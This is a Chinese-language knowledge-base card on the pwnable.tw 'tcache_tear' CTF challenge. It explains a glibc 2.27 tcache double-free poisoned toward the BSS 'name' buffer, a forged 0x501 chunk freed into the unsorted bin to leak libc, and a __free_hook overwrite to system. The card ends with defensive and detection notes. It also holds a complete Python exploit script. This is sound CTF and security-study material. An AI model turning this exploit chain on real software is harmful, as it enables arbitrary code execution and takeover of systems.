---
id: binary-pwn-heap-tcache-tear-bss-fake-large-unsorted-leak-freehook
title: tcache_tear：2.27 tcache double free 毒化到 BSS name，伪造 0x501 large 范围假块 free 进 unsorted bin 借 Info 打印泄露 libc，再改 __free_hook 为 system
type: scenario
domain: binary
path: binary/pwn/heap
technique: tcache-dup-bss-fake-large-chunk-unsorted-leak-freehook
tags:
- pwn
- heap
- glibc227
- tcache
- double-free
- unsorted-bin
- bss
- fake-chunk
- large-bin
- libc-leak
- free-hook
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
affected_versions: glibc 2.27（原文题目环境 2.27-3ubuntu1.6）
verification:
  verified_by: verifier-V1024
  verified_at: '2026-12-10T04:15:10+08:00'
  notes: 已对照原文与截图核对：图41 tcache_tear 菜单 1.Malloc/2.Free/3.Info/4.Exit；图43 Info 源码 printf(Name :)+write(1,&name,0x20)，为泄露出口。exp 流程（Name 写 p64(0)+p64(0x501)；0x50 dup 毒化 name+0x500 写两枚 0x21；0x70 dup 毒化 name+0x10、free 使块头回到 name 进 unsorted；info 泄露-0x3ebca0；0x90 dup 改 __free_hook=system；0xb0 /bin/sh free 触发）与卡内步骤一致。已修正两处表述：1) 启动 name 读取由 0x20 改为 0x10 字节（exp 仅发送 16 字节即继续）；2) chunksize_nomask 相关内容修正为「掩码后的 chunksize 才归一 0x11→0x10」，并保留 0x21 布局说明。affected_versions 按原文 2.27-3ubuntu1.6 保留。dedup 除自匹配外均为 related（tcache poison → free_hook 通用型等不同链）；未本机复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-tcache-tear-bss-fake-large-unsorted-leak-freehook/
draft: false
kb_aliases:
- pwnable.tw tcache_tear
- tcache double free
- BSS 伪造 unsorted 块
- 0x501 假块
- name 输出泄露
- free_hook system
- large bin 范围假块
---

## 一句话结论

glibc 2.27 的 tcache 在 free 时既不检查 double free 也不校验目标是否来自堆：对同一 chunk 连续 free 两次得到 `chunk→chunk` 自环链后，改写 next 指针即可让后续 malloc 返回 BSS 中任意地址。tcache_tear 中先用这个原语把用户指针毒化到 name 缓冲区内部（chunk 头落在已预置 `size=0x501` 的 name 起点），再 `free` 该指针，让这块 large bin 范围的 BSS 假块进入 unsorted bin；unsorted bin 的 libc 指针被写进 name 前 0x20 字节，而程序的 Info 功能正好 `write(1, name, 0x20)`，直接泄露 libc；之后再次 tcache 毒化把 `__free_hook` 改成 `system`，free 一个 `/bin/sh` 块拿 shell。

## 原理

- **程序原语**：启动时读 0x10 字节进全局 `name`（exp 恰好发送 `p64(0)+p64(0x501)` 共 16 字节后程序即继续）；菜单 1 Malloc（只给 size，内部返回新 chunk 并记为最近一次）、2 Free（释放最近一次 malloc 的指针，且不置空）、3 Info（`write(1, &name, 0x20)`）、4 Exit。保护：Full RELRO、Canary、NX、No PIE、FORTIFY。
- **2.27 tcache double free 无检查**：把同一块连续 free 两次，`tcache_push` 不做链表头比较、无 key 字段（key 到 2.29 才加入），链表现为 `chunk→chunk` 自环；连续两次 malloc 都会返回同一块，第二次 malloc 前改写它的 next 指针即可把下一次分配导向前方任意地址。`tcache_get` 只做「链表非空」断言，不校验目标 chunk 的 size/来源。
- **为什么 free 一个用户指针能造 unsorted 块**：glibc 的 free 按 `chunk = mem - 0x10` 定位块头。把毒化的目标取为 `name+0x10`，malloc 会返回 `name+0x10` 作为用户指针；对它 `free()` 时块头正好落回 name 起点，而启动阶段已向 name 写入 `prev_size=0、size=0x501`，于是 glibc 把这块 BSS 内存当作一个 0x500 的 chunk 处理。
- **为什么 size 取 0x501（large bin 范围）**：2.27 中 chunk size ≤0x410 的释放会先进入 tcache，small bin 尺寸也可能被 tcache 截留；要拿到 unsorted bin 里的 `main_arena` 指针，假块必须大于 tcache 上限。0x500 的 chunksize（raw 0x501）落在 large bin 范围，free 时直接链入 unsorted bin，fd/bk 写入 `main_arena+0x60`（本例对应该 libc 的 `libc+0x3ebca0`）。
- **后续假 chunk**：`_int_free` 会检查 `nextchunk = name+0x500` 的 size：不能 ≤ `2*SIZE_SZ`（raw size 0x21 掩码后为 0x20，满足大于 0x10）且 PREV_INUSE 必须为 1。因此需要在 name+0x500、name+0x520 处各伪造一枚 raw size=0x21 的 chunk——通过又一次 0x50 tcache 毒化把分配目标指到 `name+0x500` 并写入 `p64(0)+p64(0x21)+b'a'*0x10` 两段即可。
- **Info 泄露**：假块被 free 进 unsorted bin 后，`name+0x10`（chunk fd）与 `name+0x18`（bk）都被写成 unsorted bin 头指针；Info 的 `write(1, name, 0x20)` 把 prev_size、size、fd、bk 原样输出，从输出里截取 `0x7f` 结尾的 6 字节即得 libc 指针。
- **收尾打 `__free_hook`**：`add(0x90)` 时 malloc 从 unsorted bin 切分这块 0x500 假块，返回 name+0x10 作为用户指针，假块 size 被改写成请求尺寸；随后对它 `free();free()` 形成 tcache dup，改 next 指向 `__free_hook`，分配两次后写入 `system`；再 malloc 一块写入 `/bin/sh`，free 即触发 `__free_hook` → `system("/bin/sh")`。

## 触发条件

- glibc 2.27（tcache 无 double free 检查、无 key；原文题目环境 2.27-3ubuntu1.6；本地环境打不通、远程成功，偏移需按目标 libc 重算）。
- No PIE，BSS 中有一个内容可控、会被定长打印的全局缓冲区（本例 name 0x602060），且启动读入长度足够写下假块头和后续伪造内容（本例先写 0x10 字节，后续区块靠 tcache 毒化分配写入）。
- 程序提供无索引 free（释放最近一次 malloc）且不置空指针，可对同一块连续 free 两次。
- 目标 libc 已知：`__free_hook`、`system` 与 unsorted bin 头偏移（本例 0x3ebca0）。
- 假块 size 必须大于 tcache 覆盖范围（0x410），原文用 0x501；后续相邻块 size 需 > `2*SIZE_SZ` 且 PREV_INUSE=1。

## 利用步骤

1. Name 阶段写入 `p64(0) + p64(0x501)`，在 name（0x602060）预置假块头。
2. `add(0x50); free(); free()` 形成 0x50 tcache dup。
3. `add(0x50, p64(name+0x500))` 取回原块并毒化 next；`add(0x50)` 再次取回原块；`add(0x50, p64(0)+p64(0x21)+b'a'*0x10+p64(0)+p64(0x21)+b'a'*0x10)` 返回 `name+0x500`，写入两枚 0x21 假 chunk。
4. `add(0x70); free(); free()` 形成 0x70 tcache dup；`add(0x70, p64(name+0x10))` 毒化 next；`add(0x70)` 取回原块；`add(0x70, b'deadbeef')` 返回 `name+0x10`；随后 `free()` 对该指针释放：块头 = name、size = 0x501，BSS 假块进入 unsorted bin。
5. `info()` 打印 name 前 0x20 字节，读 fd/bk 算 `libc_base = leak - 0x3ebca0`。
6. `add(0x90)` 从 unsorted bin 切出假块（返回 name+0x10），`free();free()` 对它做 0x90 tcache dup；`add(0x90, p64(free_hook))`、`add(0x90)`、`add(0x90, p64(system))` 把 `__free_hook` 改为 system。
7. `add(0xb0, b'/bin/sh\x00')` 后 `free()` 触发 `system("/bin/sh")`。

## PoC

```python
# 关键步骤（glibc 2.27，No PIE；name=0x602060，偏移按原文目标 libc）
io.recvuntil(b'Name:')
io.send(p64(0) + p64(0x501))          # name 处预置 0x501 假块
add(0x50)
free(); free()                         # tcache dup（2.27 无检查）
add(0x50, p64(name + 0x500))           # 毒化 next -> name+0x500
add(0x50)
add(0x50, p64(0) + p64(0x21) + b'a'*0x10 +
            p64(0) + p64(0x21) + b'a'*0x10)  # 两枚 0x21 后续假块
add(0x70)
free(); free()                         # 0x70 tcache dup
add(0x70, p64(name + 0x10))            # 毒化 next -> name+0x10
add(0x70)
add(0x70, b'deadbeef')                 # 返回 name+0x10
free()                                 # 块头回退到 name，size=0x501 -> unsorted bin
info()
libc_base = u64(io.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - 0x3ebca0
add(0x90); free(); free()              # 切出假块后 tcache dup
add(0x90, p64(libc_base + libc.sym['__free_hook']))
add(0x90)
add(0x90, p64(libc_base + libc.sym['system']))
add(0xb0, b'/bin/sh\x00')
free()                                 # __free_hook("/bin/sh") -> system
```

## 变体与关联

- 同文章 2.23 版本（另一题）没有 tcache，改用 fastbin dup 把 BSS 假块取出并改 size=0x91 后 free 进 unsorted bin，见 [[binary-pwn-heap-bss-name-fake-chunk-unsorted-leak-malloc-hook]]；两题共享「BSS 可打印缓冲区当泄露出口」的思路，差别在 dup 原语与假块尺寸选择。
- tcache 时代演进：2.29 加入 key 后连续 double free 被检测，需要 key 清空/换块技巧（如 [[binary-pwn-heap-glibc231-tcache-key-clear-repeated-free-freehook]]）；2.32+ safe-linking 要求 next 指针按堆地址编码，需先泄露堆地址。
- 一般 unsorted bin 泄露用真实大 chunk + UAF show，见 [[binary-pwn-heap-uaf-unsorted-bin-libc-leak]]；本卡在「堆上拿不到可读 chunk、只有 BSS 打印口」时用假块替代。
- free 假 unsorted 块时规避合并/尺寸检查的其它技巧见 [[binary-pwn-heap-fake-unsorted-chunk-prev-inuse-merge-bypass]]。
- 边界：2.27 tcache 上限 0x410，假块必须大于该值才能进 unsorted bin；后续假块 size 用 0x21（nomask 原始值 0x21 > 0x10、掩码后 0x20 > 0x10，P=1）；若某版本的 `_int_free` 最小 size 检查改用掩码后的 `chunksize`（而非 `chunksize_nomask`），0x11 会被归一为 0x10 触发 `free(): invalid next size (normal)`，需加大后续假块 size；毒化目标需对齐；`__free_hook` 在 glibc 2.34+ 已移除；原文明确本地环境打不通、远程成功，libc 偏移与堆/栈环境需按目标重算。

## 检测与防御

- **代码侧**：Free 后立即置空指针并记录已释放状态；Info 打印全局缓冲区时使用定长（不在 BSS 暴露可打印且可控的缓冲区）；限制连续 free 同一对象。
- **分配器/加固**：升级 glibc 启用 tcache key（2.29+）与 safe-linking（2.32+）；开启 PIE 隐藏 BSS 地址；`MALLOC_CHECK_`/hardened allocator。
- **检测特征**：tcache 链或 `entries` 指向 .bss 等非堆地址；unsorted bin 中出现非堆地址的 chunk；BSS 中出现 0x501/0x21 的伪造 size 序列；`__free_hook`/`__malloc_hook` 被写入非 libc 值；free 报 `free(): invalid next size (normal)` 或 `free(): invalid pointer`。
